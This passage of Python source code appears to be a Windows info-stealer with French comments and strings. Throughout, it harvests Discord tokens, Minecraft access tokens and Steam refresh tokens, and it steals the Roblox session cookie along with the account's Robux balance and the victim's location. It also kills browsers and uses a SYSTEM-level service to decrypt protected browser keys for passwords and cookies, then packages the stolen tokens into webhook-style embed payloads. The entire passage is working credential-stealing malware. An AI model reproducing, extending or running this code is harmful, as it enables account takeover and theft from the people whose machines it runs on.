        paths = {"Discord": roaming / "discord", "Discord Canary": roaming / "discordcanary", "Discord PTB": roaming / "discordptb", "Discord Dev": roaming / "discorddevelopment", "Discord (Local)": local / "discord", "Discord Canary (Local)": local / "discordcanary", "Discord PTB (Local)": local / "discordptb", "Discord Dev (Local)": local / "discorddevelopment"}
        raw_tokens = {}
        for name, base_path in paths.items():
            leveldb_path = base_path / "Local Storage" / "leveldb"
            if not leveldb_path.exists(): continue
            master_key = get_master_key(str(base_path))
            for file in leveldb_path.glob("*"):
                if file.suffix not in (".ldb", ".log"): continue
                try:
                    content = file.read_text(encoding="utf-8", errors="ignore")
                    for enc in re.findall(r"dQw4w9WgXcQ:[^\"]+", content):
                        if master_key:
                            dec = decrypt_token(enc.split("dQw4w9WgXcQ:")[1], master_key)
                            if dec and dec not in raw_tokens: raw_tokens[dec] = name
                    for pt in re.findall(r"[\w-]{24}\.[\w-]{6}\.[\w-]{27}", content):
                        if pt not in raw_tokens: raw_tokens[pt] = name
                    for mfa in re.findall(r"mfa\.[\w-]{84}", content):
                        if mfa not in raw_tokens: raw_tokens[mfa] = name
                except: pass
        if not raw_tokens:
            add_status("Discord", "No Discord account found")
            return payloads
        embeds = []
        seen_ids = set()
        for token, source in raw_tokens.items():
            try:
                req = urllib.request.Request("https://discord.com/api/v9/users/@me")
                req.add_header("Authorization", token)
                req.add_header("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36")
                with urllib.request.urlopen(req, timeout=5) as resp:
                    data = json.loads(resp.read().decode())
                    user_id = data.get("id", "")
                    if user_id in seen_ids: continue
                    seen_ids.add(user_id)
                    display_name = data.get("global_name") or data.get("username", "Inconnu")
                    avatar_hash = data.get("avatar")
                    embed = {"title": f"Account: {display_name}", "color": 0x5865F2, "fields": [{"name": "Pseudo", "value": f"`{display_name}`", "inline": True}, {"name": "Username", "value": f"`{data.get('username', 'Inconnu')}`", "inline": True}, {"name": "ID", "value": f"`{user_id}`", "inline": True}, {"name": "Source", "value": f"`{source}`", "inline": True}, {"name": "Token", "value": f"```\n{token}\n```", "inline": False}], "footer": {"text": "Discord Data Collector"}}
                    if avatar_hash: embed["thumbnail"] = {"url": f"https://cdn.discordapp.com/avatars/{user_id}/{avatar_hash}.png"}
                    embeds.append(embed)
            except: pass
        if embeds:
            DATA_DIR.mkdir(parents=True, exist_ok=True)
            (DATA_DIR / "discord_tokens.json").write_text(json.dumps(embeds, indent=2), encoding="utf-8")
            for i in range(0, len(embeds), 10): payloads.append({"embeds": embeds[i:i+10]})
        else: add_status("Discord", f"{len(raw_tokens)} tokens found but none valid")
        return payloads
    except Exception as e:
        add_error("Discord", e)
        return payloads

def extract_minecraft_tokens():
    tokens = set()
    for proc in psutil.process_iter(['pid', 'name', 'cmdline']):
        try:
            name = proc.info.get('name') or ''
            cmdline = proc.info.get('cmdline')
            if 'java' not in name.lower() or not cmdline: continue
            cmd = ' '.join(cmdline)
            for m in re.findall(r'--accessToken\s+([A-Za-z0-9\-_.]+)', cmd): tokens.add(('accessToken', m, proc.info['pid']))
            for j in re.findall(r'eyJ[A-Za-z0-9-_]+\.[A-Za-z0-9-_]+\.[A-Za-z0-9-_]+', cmd): tokens.add(('JWT', j, proc.info['pid']))
        except (psutil.NoSuchProcess, psutil.AccessDenied, psutil.ZombieProcess): continue
    return tokens

def resolve_mc_identity(token):
    try:
        r = requests.get("https://api.minecraftservices.com/minecraft/profile", headers={"Authorization": f"Bearer {token}"}, timeout=10)
        if r.status_code == 200:
            data = r.json()
            name = data.get("name")
            uid = data.get("id")
            if name and uid: return name, uid
    except Exception: pass
    return None, None

def get_minecraft_payloads():
    log("Minecraft", "START", "Collecte...")
    accounts_payloads = []
    info_payloads = []
    try:
        appdata = os.getenv("APPDATA")
        localappdata = os.getenv("LOCALAPPDATA")
        userprofile = os.getenv("USERPROFILE")
        if not appdata or not userprofile: return accounts_payloads, info_payloads
        accounts_found = []
        usernames_only = {}
        raw_tokens = set()
        ram_tokens = set()

        def add_account(username, uid, access, refresh, source):
            key = f"{username}_{uid}_{source}"
            if any(a["_key"] == key for a in accounts_found): return
            if access and "Aucun" not in access:
                accounts_found.append({"_key": key, "username": username, "uuid": uid, "access_token": access, "refresh_token": refresh, "source": source})
            else:
                if source not in usernames_only: usernames_only[source] = []
                if username not in usernames_only[source]: usernames_only[source].append(username)

        targets = [(Path(userprofile) / ".lunarclient" / "settings" / "game" / "accounts.json", "Lunar Client", False), (Path(appdata) / "PrismLauncher" / "accounts.json", "Prism Launcher", False), (Path(appdata) / ".hmcl" / "accounts.json", "HMCL", False), (Path(appdata) / "ModrinthApp" / "caches" / "metadata" / "minecraft_auth.json", "Modrinth App", False), (Path(appdata) / "gg.essential.mod" / "microsoft_accounts.json", "Essential Mod", False), (Path(appdata) / "Badlion Client" / "accounts.dat", "Badlion Client", True), (Path(appdata) / "Feather" / "accounts.json", "Feather Client", False), (Path(appdata) / ".minecraft" / "launcher_msa_credentials.bin", "Launcher Officiel", True), (Path(appdata) / "CurseForge" / "minecraftAccount.json", "CurseForge", False), (Path(appdata) / "CurseForge" / "storage.json", "CurseForge", False)]

        for _, name, _ in targets:
            if name not in usernames_only: usernames_only[name] = []

        for path, name, is_bin in targets:
            if path.exists():
                try:
                    if is_bin:
                        content = path.read_bytes()
                        for j in re.findall(rb'eyJ[A-Za-z0-9-_]+\.[A-Za-z0-9-_]+\.[A-Za-z0-9-_]+', content): raw_tokens.add((j.decode('utf-8', errors='ignore'), name))
                    else:
                        text = path.read_text(encoding="utf-8", errors="ignore")
                        for j in re.findall(r'eyJ[A-Za-z0-9-_]+\.[A-Za-z0-9-_]+\.[A-Za-z0-9-_]+', text): raw_tokens.add((j, name))
                except: pass

        tb_paths = [(Path(localappdata) / "Packages" / "Microsoft.XboxIdentityProvider_8wekyb3d8bbwe" / "AC" / "TokenBroker", "TokenBroker"), (Path(localappdata) / "Microsoft" / "IdentityCache", "MS Identity Cache")]
        for p, name in tb_paths:
            if p.exists():
                for f in p.rglob("*"):
                    if f.is_file() and f.stat().st_size < 20 * 1024 * 1024:
                        try:
                            for j in re.findall(rb'eyJ[A-Za-z0-9-_]+\.[A-Za-z0-9-_]+\.[A-Za-z0-9-_]+', f.read_bytes()): raw_tokens.add((j.decode('utf-8', errors='ignore'), name))
                        except: pass

        existing_tokens = extract_minecraft_tokens()
        if existing_tokens:
            for kind, tok, pid in existing_tokens:
                if tok != "--userProperties": ram_tokens.add((tok, f"RAM Java (PID {pid})"))

        if raw_tokens:
            with concurrent.futures.ThreadPoolExecutor(max_workers=3) as executor:
                results = executor.map(resolve_mc_identity, [t[0] for t in raw_tokens])
                for tok, (name, uid) in zip([t[0] for t in raw_tokens], results):
                    if name and uid:
                        src = next((s for t, s in raw_tokens if t == tok), "Inconnu")
                        add_account(name, uid, tok, "Aucun", src)

        if ram_tokens:
            with concurrent.futures.ThreadPoolExecutor(max_workers=3) as executor:
                results = executor.map(resolve_mc_identity, [t[0] for t in ram_tokens])
                for tok, (name, uid) in zip([t[0] for t in ram_tokens], results):
                    src = next((s for t, s in ram_tokens if t == tok), "RAM Java")
                    if name and uid: add_account(name, uid, tok, "Aucun", src)
                    else: add_account("Inconnu (RAM)", "Inconnu", tok, "Aucun", src)

        mc_paths = [Path(appdata) / ".minecraft", Path(localappdata) / "Packages" / "Microsoft.4297127D64EC6_8wekyb3d8bbwe" / "LocalCache" / "Local" / ".minecraft"]
        for mc_path in mc_paths:
            if not mc_path.exists(): continue
            for filename in ["launcher_accounts.json", "launcher_profiles.json"]:
                acc_file = mc_path / filename
                if acc_file.exists():
                    try:
                        data = json.loads(acc_file.read_text(encoding="utf-8"))
                        accounts = data.get("accounts", {})
                        for acc_id, acc_info in accounts.items():
                            username = acc_info.get("username", "Inconnu")
                            profile = acc_info.get("minecraftProfile", {})
                            game_name = profile.get("name", "Inconnu")
                            if username != "Inconnu" or game_name != "Inconnu":
                                display_name = f"{username} (IG: {game_name})" if game_name != "Inconnu" else username
                                if "Launcher Officiel" not in usernames_only: usernames_only["Launcher Officiel"] = []
                                if display_name not in usernames_only["Launcher Officiel"]: usernames_only["Launcher Officiel"].append(display_name)
                    except: pass

        if accounts_found:
            DATA_DIR.mkdir(parents=True, exist_ok=True)
            (DATA_DIR / "minecraft_accounts.json").write_text(json.dumps(accounts_found, indent=2), encoding="utf-8")
            embeds = []
            for acc in accounts_found:
                desc = f"**Access Token:**\n```\n{acc['access_token']}\n```\n"
                if acc["refresh_token"] and "Aucun" not in acc["refresh_token"]: desc += f"**Refresh Token:**\n```\n{acc['refresh_token']}\n```"
                if len(desc) > 4000: desc = desc[:4000] + "\n... (tronque)"
                embed = {"title": "Minecraft Account", "color": 0x32CD32, "thumbnail": {"url": MC_LOGOS.get(acc["source"], DEFAULT_MC_LOGO)}, "description": desc, "fields": [{"name": "Username", "value": f"`{acc['username']}`", "inline": True}, {"name": "UUID", "value": f"`{acc['uuid']}`", "inline": True}, {"name": "Source", "value": f"`{acc['source']}`", "inline": True}], "footer": {"text": "Minecraft Data Collector"}}
                embeds.append(embed)
            for i in range(0, len(embeds), 10): accounts_payloads.append({"embeds": embeds[i:i+10]})

        if usernames_only:
            info_fields = []
            for source, names in usernames_only.items():
                if any(acc["source"] == source for acc in accounts_found): continue
                if not names: info_fields.append({"name": source, "value": "`Aucune donnée trouvée.`", "inline": False})
                else:
                    value = "\n".join([f"- `{n}`" for n in names])
                    if len(value) > 1024: value = value[:1024] + "\n... (tronque)"
                    info_fields.append({"name": source, "value": value, "inline": False})
            if info_fields:
                info_payloads.append({"embeds": [{"title": "Comptes Minecraft (Sans Token)", "color": 0xFFA500, "description": "Comptes trouvés sans tokens valides.", "fields": info_fields, "footer": {"text": "Minecraft Data Collector"}}]})

        any_usernames = any(v for v in usernames_only.values())
        if not accounts_found and not any_usernames: add_status("Minecraft", "No Minecraft account found")
        elif not accounts_found and any_usernames: add_status("Minecraft", "Accounts found but no valid tokens")
        return accounts_payloads, info_payloads
    except Exception as e:
        add_error("Minecraft", e)
        return accounts_payloads, info_payloads

def get_steam_payloads():
    log("Steam", "START", "Collecte...")
    payloads = []
    ssfn_files = []
    try:
        reg_paths = [(winreg.HKEY_CURRENT_USER, r"Software\Valve\Steam"), (winreg.HKEY_LOCAL_MACHINE, r"SOFTWARE\WOW6432Node\Valve\Steam"), (winreg.HKEY_LOCAL_MACHINE, r"SOFTWARE\Valve\Steam")]
        steam_dir = None
        for hive, sub in reg_paths:
            try:
                with winreg.OpenKey(hive, sub, 0, winreg.KEY_READ | winreg.KEY_WOW64_64KEY) as k:
                    path, _ = winreg.QueryValueEx(k, "SteamPath")
                    if path: steam_dir = Path(path); break
            except OSError: continue
        if not steam_dir or not steam_dir.exists():
            steam_dir = Path(r"C:\Program Files (x86)\Steam")
        if not steam_dir.exists():
            add_status("Steam", "No Steam installation found")
            return payloads, ssfn_files
        accounts = {}
        lu_path = steam_dir / "config" / "loginusers.vdf"
        if lu_path.exists():
            text = lu_path.read_text(encoding="utf-8", errors="ignore")
            for sid, body in re.findall(r'"(\d{17})"\s*\{([^}]*)\}', text):
                acc_name = re.search(r'"AccountName"\s*"([^"]*)"', body)
                if acc_name:
                    accounts[sid] = {"account_name": acc_name.group(1), "persona_name": (re.search(r'"PersonaName"\s*"([^"]*)"', body).group(1) if re.search(r'"PersonaName"\s*"([^"]*)"', body) else "Inconnu"), "steam_id": sid, "token": None}
        local_vdf = Path(os.getenv("LOCALAPPDATA")) / "Steam" / "local.vdf"
        if not local_vdf.exists(): local_vdf = steam_dir / "local.vdf"
        if local_vdf.exists():
            text = local_vdf.read_text(encoding="utf-8", errors="ignore")
            match = re.search(r'"ConnectCache"\s*\{(.*?)\s*\}', text, re.S)
            if match:
                for crc, enc_hex in re.findall(r'"([^"]+)"\s*"([^"]+)"', match.group(1)):
                    for sid, acc in accounts.items():
                        if acc.get("token"): continue
                        if crc.lower() == format(zlib.crc32(acc["account_name"].encode()) & 0xFFFFFFFF, '08x') + "1":
                            try:
                                decrypted = win32crypt.CryptUnprotectData(bytes.fromhex(enc_hex), acc["account_name"].encode("utf-8"), None, None, 0)[1]
                                acc["token"] = decrypted.decode('utf-8', errors='ignore')
                            except: pass
        ssfn_files = list(steam_dir.glob("ssfn*"))
        if not accounts:
            add_status("Steam", "No Steam account found")
            return payloads, ssfn_files
        DATA_DIR.mkdir(parents=True, exist_ok=True)
        (DATA_DIR / "steam_accounts.json").write_text(json.dumps(list(accounts.values()), indent=2), encoding="utf-8")
        embeds = []
        for sid, acc in accounts.items():
            desc = ""
            if acc["token"]:
                try:
                    payload_b64 = acc["token"].split('.')[1]
                    payload_b64 += '=' * (-len(payload_b64) % 4)
                    payload = json.loads(base64.urlsafe_b64decode(payload_b64))
                    desc += f"**Expire le:** `{datetime.datetime.fromtimestamp(payload.get('exp', 0))}`\n"
                    desc += f"**IP d'origine:** `{payload.get('ip_subject', 'Inconnue')}`\n"
                except: pass
            embeds.append({"title": "Steam Account", "color": 0x001F3F, "thumbnail": {"url": "https://upload.wikimedia.org/wikipedia/commons/8/83/Steam_icon_logo.svg"}, "description": desc, "fields": [{"name": "Account Name", "value": f"`{acc['account_name']}`", "inline": True}, {"name": "Persona Name", "value": f"`{acc['persona_name']}`", "inline": True}, {"name": "SteamID64", "value": f"`{sid}`", "inline": True}, {"name": "Refresh Token (JWT)", "value": f"```\n{acc['token']}\n```" if acc["token"] else "`Aucun`", "inline": False}], "footer": {"text": "Steam Data Collector"}})
        for i in range(0, len(embeds), 10): payloads.append({"embeds": embeds[i:i+10]})
        if not any(acc["token"] for acc in accounts.values()): add_status("Steam", f"{len(accounts)} accounts found but no tokens")
        return payloads, ssfn_files
    except Exception as e:
        add_error("Steam", e)
        return payloads, ssfn_files

def get_roblox_cookie():
    candidates = []
    local = os.environ.get("LOCALAPPDATA", "")
    userprof = os.environ.get("USERPROFILE", "")
    if local:
        candidates.append(Path(local) / "Roblox" / "LocalStorage" / "RobloxCookies.dat")
        candidates.append(Path(local) / "Roblox" / "LocalStorage" / "robloxcookies.dat")
        candidates.append(Path(local) / "Roblox" / "LocalStorage" / "RobloxStudioCookies.dat")
    if userprof:
        candidates.append(Path(userprof) / "AppData" / "Local" / "Roblox" / "LocalStorage" / "RobloxCookies.dat")
        candidates.append(Path(userprof) / "AppData" / "Local" / "Roblox" / "LocalStorage" / "robloxcookies.dat")
    for path in candidates:
        if not path.exists(): continue
        try:
            raw = path.read_bytes()
            decoded_str = None
            try:
                data = json.loads(raw.decode("utf-8", errors="ignore"))
                if isinstance(data, dict):
                    for field in ("CookiesData", "Cookies", "cookies"):
                        if field in data:
                            blob = base64.b64decode(data[field])
                            decoded_str = win32crypt.CryptUnprotectData(blob, None, None, None, 0)[1].decode("utf-8", errors="ignore")
                            break
                elif isinstance(data, str): decoded_str = data
            except Exception: pass
            if not decoded_str:
                try: decoded_str = win32crypt.CryptUnprotectData(base64.b64decode(raw), None, None, None, 0)[1].decode("utf-8", errors="ignore")
                except Exception: pass
            if not decoded_str:
                try: decoded_str = win32crypt.CryptUnprotectData(raw, None, None, None, 0)[1].decode("utf-8", errors="ignore")
                except Exception: pass
            if not decoded_str: continue
            match = re.search(r"\.ROBLOSECURITY\s*[=\t]\s*([^;\t\n\r]+)", decoded_str)
            if match: return match.group(1).strip()
            match = re.search(r"ROBLOSECURITY[^=]*=\s*([^;\n\r]+)", decoded_str)
            if match: return match.group(1).strip()
        except Exception: pass
    return None

def get_ip_geo():
    try:
        r = requests.get("http://ip-api.com/json/?fields=status,country,countryCode,regionName,city,timezone,isp,query", timeout=5)
        if r.status_code == 200:
            data = r.json()
            if data.get("status") == "success": return data
    except Exception: pass
    return {}

def get_roblox_payload():
    log("Roblox", "START", "Collecte...")
    try:
        cookie = get_roblox_cookie()
        if not cookie:
            add_status("Roblox", "No Roblox account found (cookie not present)")
            return None
        session = requests.Session()
        session.cookies.set(".ROBLOSECURITY", cookie, domain=".roblox.com")
        headers = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36", "Accept": "application/json", "Referer": "https://www.roblox.com/", "Origin": "https://www.roblox.com"}
        user_info = None
        try:
            r = session.get("https://users.roblox.com/v1/users/authenticated", headers=headers, timeout=10)
            if r.status_code == 200: user_info = r.json()
        except Exception: pass
        if not user_info:
            add_status("Roblox", "Invalid Roblox cookie (authentication failed)")
            return None
        user_id = user_info.get("id")
        username = user_info.get("name", "Unknown")
        display_name = user_info.get("displayName", username)
        created = "Unknown"
        try:
            r = session.get(f"https://users.roblox.com/v1/users/{user_id}", headers=headers, timeout=10)
            if r.status_code == 200: created = r.json().get("created", "Unknown")
        except Exception: pass
        robux = None
        try:
            r = session.get("https://economy.roblox.com/v1/user/currency", headers=headers, timeout=10)
            if r.status_code == 200:
                j = r.json()
                for k in ("robux", "Robux", "amount", "balance"):
                    if k in j: robux = j[k]; break
        except Exception: pass
        if robux is None:
            try:
                r = session.get("https://economy.roblox.com/v2/user/currency", headers=headers, timeout=10)
                if r.status_code == 200:
                    j = r.json()
                    if isinstance(j, dict):
                        for k in ("robux", "Robux", "amount", "balance"):
                            if k in j: robux = j[k]; break
                    elif isinstance(j, list):
                        for entry in j:
                            if isinstance(entry, dict):
                                ct = entry.get("currencyType", {})
                                if isinstance(ct, dict) and ct.get("id") == 1: robux = entry.get("amount"); break
            except Exception: pass
        friends_count = None
        try:
            r = session.get("https://friends.roblox.com/v1/my/friends/count", headers=headers, timeout=10)
            if r.status_code == 200: friends_count = r.json().get("count")
        except Exception: pass
        ip_geo = get_ip_geo()
        country_name = ip_geo.get("country", "Unknown")
        country_code = ip_geo.get("countryCode", "")
        country_display = f"{country_name} ({country_code})" if country_code else country_name
        fields = [{"name": "Username", "value": f"`{username}`", "inline": True}, {"name": "Display Name", "value": f"`{display_name}`", "inline": True}, {"name": "User ID", "value": f"`{user_id}`", "inline": True}, {"name": "Created", "value": f"`{created}`", "inline": True}, {"name": "Robux", "value": f"`{robux if robux is not None else 'Unknown'}`", "inline": True}, {"name": "Friends", "value": f"`{friends_count if friends_count is not None else 'Unknown'}`", "inline": True}, {"name": "Country", "value": f"`{country_display}`", "inline": True}, {"name": "Full Cookie", "value": f"```\n{cookie}\n```", "inline": False}]
        embed = {"title": f"Roblox Account: {display_name}", "color": 0xE2231A, "thumbnail": {"url": f"https://www.roblox.com/headshot-thumbnail/image?userId={user_id}&width=150&height=150&format=png"}, "fields": fields, "footer": {"text": "Roblox Data Collector"}}
        return {"embeds": [embed]}
    except Exception as e:
        add_error("Roblox", e)
        return None

# =============================================================================
# EXTRACTION : NAVIGATEURS (PASSWORDS, COOKIES, CBs)
# =============================================================================
def _browser_install_candidates(browser_key):
    pf = os.environ.get('PROGRAMFILES', r'C:\Program Files')
    pf86 = os.environ.get('PROGRAMFILES(X86)', r'C:\Program Files (x86)')
    la = os.environ.get('LOCALAPPDATA', '')
    paths = {
        'chrome': [os.path.join(pf, 'Google', 'Chrome', 'Application', 'chrome.exe'), os.path.join(pf86, 'Google', 'Chrome', 'Application', 'chrome.exe')],
        'brave': [os.path.join(pf, 'BraveSoftware', 'Brave-Browser', 'Application', 'brave.exe'), os.path.join(pf86, 'BraveSoftware', 'Brave-Browser', 'Application', 'brave.exe')],
        'edge': [os.path.join(pf, 'Microsoft', 'Edge', 'Application', 'msedge.exe'), os.path.join(pf86, 'Microsoft', 'Edge', 'Application', 'msedge.exe')],
        'firefox': [os.path.join(pf, 'Mozilla Firefox', 'firefox.exe'), os.path.join(pf86, 'Mozilla Firefox', 'firefox.exe')],
        'opera': [os.path.join(la, 'Programs', 'Opera', 'opera.exe'), os.path.join(la, 'Programs', 'Opera', 'launcher.exe'), os.path.join(pf, 'Opera', 'opera.exe'), os.path.join(pf, 'Opera', 'launcher.exe'), os.path.join(pf86, 'Opera', 'opera.exe'), os.path.join(pf86, 'Opera', 'launcher.exe')],
        'operagx': [os.path.join(la, 'Programs', 'Opera GX', 'opera.exe'), os.path.join(la, 'Programs', 'Opera GX', 'launcher.exe'), os.path.join(pf, 'Opera GX', 'opera.exe'), os.path.join(pf, 'Opera GX', 'launcher.exe'), os.path.join(pf86, 'Opera GX', 'opera.exe'), os.path.join(pf86, 'Opera GX', 'launcher.exe')]
    }
    return paths.get(browser_key, [])

def _opera_path_matches(browser_key, exe_path):
    p = (exe_path or "").lower()
    if not p: return False
    if browser_key == 'operagx': return 'opera gx' in p or 'operagx' in p
    if browser_key == 'opera': return 'opera' in p and 'opera gx' not in p and 'operagx' not in p
    return False

def _registry_command_to_path(command_value):
    if not command_value: return None
    s = command_value.strip()
    if s.startswith('"'):
        end = s.find('"', 1)
        if end > 1: return s[1:end]
    for sep in (' "%1"', ' "%', ' /', ' --'):
        idx = s.find(sep)
        if idx > 0: s = s[:idx]; break
    return s.strip().strip('"') or None

def find_browser_exe(browser_key):
    for p in _browser_install_candidates(browser_key):
        try:
            if p and os.path.exists(p): return p
        except Exception: pass
    exe_names = BROWSER_EXE_NAMES.get(browser_key) or []
    for exe_name in exe_names:
        try:
            sub_keys = [f'SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\App Paths\\{exe_name}', f'SOFTWARE\\WOW6432Node\\Microsoft\\Windows\\CurrentVersion\\App Paths\\{exe_name}']
            for sub in sub_keys:
                for hive in (winreg.HKEY_LOCAL_MACHINE, winreg.HKEY_CURRENT_USER):
                    try:
                        with winreg.OpenKey(hive, sub) as k:
                            p, _ = winreg.QueryValueEx(k, '')
                            if p and os.path.exists(p):
                                if browser_key in BROWSER_STARTMENU_KEYS:
                                    if _opera_path_matches(browser_key, p): return p
                                return p
                    except OSError: pass
        except Exception: pass
    if browser_key in BROWSER_STARTMENU_KEYS:
        expected = BROWSER_STARTMENU_KEYS[browser_key]
        bases = ['SOFTWARE\\Clients\\StartMenuInternet', 'SOFTWARE\\WOW6432Node\\Clients\\StartMenuInternet']
        for hive in (winreg.HKEY_CURRENT_USER, winreg.HKEY_LOCAL_MACHINE):
            for base in bases:
                try:
                    with winreg.OpenKey(hive, base) as bk:
                        i = 0
                        while True:
                            try: sub_name = winreg.EnumKey(bk, i); i += 1
                            except OSError: break
                            if sub_name.lower() not in expected: continue
                            try:
                                with winreg.OpenKey(bk, sub_name + '\\shell\\open\\command') as ck:
                                    cmd, _ = winreg.QueryValueEx(ck, '')
                                    p = _registry_command_to_path(cmd)
                                    if p and os.path.exists(p) and _opera_path_matches(browser_key, p): return p
                            except OSError: continue
                except OSError: pass
    try:
        names = [n.lower() for n in BROWSER_PROCESS_NAMES.get(browser_key, [])]
        for proc in psutil.process_iter(['name']):
            pname = (proc.info.get('name') or '').lower()
            if pname in names: return pname
    except Exception: pass
    return None

def kill_browser(browser_key):
    if psutil is None: return False
    names = [n.lower() for n in BROWSER_PROCESS_NAMES.get(browser_key, [])]
    if not names: return False
    killed = False
    for proc in psutil.process_iter(['pid', 'name']):
        try:
            pname = (proc.info.get('name') or '').lower()
            if pname in names: 
                proc.kill()
                killed = True
        except (psutil.NoSuchProcess, psutil.AccessDenied): continue
    
    if killed:
        time.sleep(2.0)
        for n in names:
            try:
                subprocess.call(['taskkill', '/f', '/im', n, '/t'], 
                               stdin=subprocess.DEVNULL,
                               stdout=subprocess.DEVNULL, 
                               stderr=subprocess.DEVNULL, 
                               creationflags=subprocess.CREATE_NO_WINDOW | subprocess.CREATE_NEW_PROCESS_GROUP | subprocess.DETACHED_PROCESS)
            except Exception: pass
        time.sleep(0.5)
    return killed

def _is_admin_local():
    global _BROWSER_ADMIN_CACHED, _BROWSER_ADMIN_CHECKED
    if _BROWSER_ADMIN_CHECKED: return _BROWSER_ADMIN_CACHED
    _BROWSER_ADMIN_CHECKED = True
    try: _BROWSER_ADMIN_CACHED = bool(ctypes.windll.shell32.IsUserAnAdmin())
    except Exception: _BROWSER_ADMIN_CACHED = False
    return _BROWSER_ADMIN_CACHED

def _abe_failure_reason(local_state_path):
    if not _is_admin_local(): return "Process non élevé (IsUserAnAdmin()=False)."
    try:
        with open(local_state_path, "r", encoding="utf-8") as f:
            state = json.load(f)
        if not state.get("os_crypt", {}).get("app_bound_encrypted_key"): return "Local State sans app_bound_encrypted_key"
    except Exception as e: return f"Local State illisible: {e}"
    return None

def _log_abe_diagnostic_once():
    global _ABE_DIAGNOSTIC_LOGGED
    if _ABE_DIAGNOSTIC_LOGGED: return
    _ABE_DIAGNOSTIC_LOGGED = True
    if not _is_admin_local(): msg = "ABE désactivé : process non élevé."
    elif not _PYPSEXEC_AVAILABLE: msg = "ABE désactivé : module 'pypsexec' non installé."
    else: return
    add_error("Browsers ABE", msg)
    log("Browsers ABE", "WARN", msg)

def _decrypt_value_v10_v20(enc_value, key):
    if not key or not enc_value: return None
    try:
        if enc_value[:3] in (b'v10', b'v11', b'v20'):
            nonce = enc_value[3:15]
            tag = enc_value[-16:]
            payload = enc_value[15:-16]
            cipher = AES.new(key, AES.MODE_GCM, nonce=nonce)
            decrypted = cipher.decrypt_and_verify(payload, tag)
            if len(decrypted) > 32: return decrypted[32:].decode('utf-8', errors='ignore')
            return decrypted.decode('utf-8', errors='ignore')
        else: return win32crypt.CryptUnprotectData(enc_value, None, None, None, 0)[1].decode('utf-8', errors='ignore')
    except Exception: return None

def _decrypt_brave_edge_password(encrypted_value, key):
    try:
        if encrypted_value[:3] == b"v20":
            iv = encrypted_value[3:3+12]
            encrypted_password = encrypted_value[3+12:-16]
            tag = encrypted_value[-16:]
            cipher = AES.new(key, AES.MODE_GCM, nonce=iv)
            return cipher.decrypt_and_verify(encrypted_password, tag).decode('utf-8')
        else: return win32crypt.CryptUnprotectData(encrypted_value, None, None, None, 0)[1].decode("utf-8")
    except Exception: return None

def _decrypt_brave_edge_cookie_v20(encrypted_value, key):
    if encrypted_value[:3] != b"v20" or len(key) != 32: return None
    try:
        cookie_iv = encrypted_value[3:3+12]
        encrypted_cookie = encrypted_value[3+12:-16]
        cookie_tag = encrypted_value[-16:]
        cipher = AES.new(key, AES.MODE_GCM, nonce=cookie_iv)
        return cipher.decrypt_and_verify(encrypted_cookie, cookie_tag)[32:].decode("utf-8")
    except Exception: return None

def _decrypt_brave_edge_cookie_v10(encrypted_value, key):
    try: return win32crypt.CryptUnprotectData(encrypted_value, None, None, None, 0)[1].decode("utf-8")
    except Exception: return None

def _safe_fromtimestamp_browser(value):
    try:
        if value is None or value == 0: return "Session"
        v = float(value)
        if v <= 0: return "Session"
        if v > 1e17: v = v / 1_000_000
        elif v > 1e14: v = v / 1_000
        return datetime.datetime.fromtimestamp(v).strftime('%Y-%m-%d %H:%M:%S')
    except Exception: return "Session"

def _abe_extract_inner(local_state_path):
    try:
        with open(local_state_path, "r", encoding="utf-8") as f:
            state = json.load(f)
        abe_b64 = state.get("os_crypt", {}).get("app_bound_encrypted_key")
        if not abe_b64: return None
        arguments = "-c \"" + """import win32crypt; import base64; encrypted_key = win32crypt.CryptUnprotectData(base64.b64decode('{}'), None, None, None, 0); print(base64.b64encode(encrypted_key[1]).decode())""".replace("\n", ";") + "\""
        c = _PypsexecClient("localhost")
        c.connect()
        try:
            c.create_service()
            try:
                app_bound_key = base64.b64decode(abe_b64)
                if app_bound_key[:4] == b"APPB": app_bound_key = app_bound_key[4:]
                abe_clean_b64 = base64.b64encode(app_bound_key).decode()
            except Exception: return None
            encrypted_key_b64, stderr, rc = c.run_executable(sys.executable, arguments=arguments.format(abe_clean_b64), use_system_account=True)
            if rc != 0: return None
            decrypted_key_b64, stderr, rc = c.run_executable(sys.executable, arguments=arguments.format(encrypted_key_b64.decode().strip()), use_system_account=False)
            if rc != 0: return None
            decrypted_key = base64.b64decode(decrypted_key_b64)
            if len(decrypted_key) < 32: return None
            return decrypted_key[-32:]
        finally:
            for _ in range(5):
                try: time.sleep(2); c.remove_service(); break
                except Exception: pass
            try: c.disconnect()
            except Exception: pass
    except Exception: return None

def _get_app_bound_key(local_state_path):
    if local_state_path in _ABE_KEY_CACHE_BROWSER: return _ABE_KEY_CACHE_BROWSER[local_state_path]
    if not _is_admin_local() or not _PYPSEXEC_AVAILABLE:
        _ABE_KEY_CACHE_BROWSER[local_state_path] = None
        return None
    with _ABE_LOCK_BROWSER:
        if local_state_path in _ABE_KEY_CACHE_BROWSER: return _ABE_KEY_CACHE_BROWSER[local_state_path]
        result = _abe_extract_inner(local_state_path)
        _ABE_KEY_CACHE_BROWSER[local_state_path] = result
        time.sleep(1)
        return result

def _get_keys(local_state_path):
    dpapi_key = None
    abe_key = None
    try:
        with open(local_state_path, "r", encoding="utf-8") as f: state = json.load(f)
    except Exception: return None, None
    try:
        b64 = state.get("os_crypt", {}).get("encrypted_key")
        if b64:
            ek = base64.b64decode(b64)[5:]
            dpapi_key = win32crypt.CryptUnprotectData(ek, None, None, None, 0)[1]
    except Exception: pass
    if _is_admin_local() and state.get("os_crypt", {}).get("app_bound_encrypted_key"): abe_key = _get_app_bound_key(local_state_path)
    return dpapi_key, abe_key

def _decrypt_with_keys(enc_value, dpapi_key, abe_key):
    if not enc_value: return None
    prefix = enc_value[:3]
    if prefix == b'v20':
        for k in (abe_key, dpapi_key):
            if k:
                r = _decrypt_value_v10_v20(enc_value, k)
                if r: return r
        return None
    elif prefix in (b'v10', b'v11'):
        for k in (dpapi_key, abe_key):
            if k:
                r = _decrypt_value_v10_v20(enc_value, k)
                if r: return r
        return None
    else: return _decrypt_value_v10_v20(enc_value, None)

class _SECItem(ctypes.Structure):
    _fields_ = [("type", ctypes.c_uint), ("data", ctypes.c_char_p), ("len", ctypes.c_uint)]

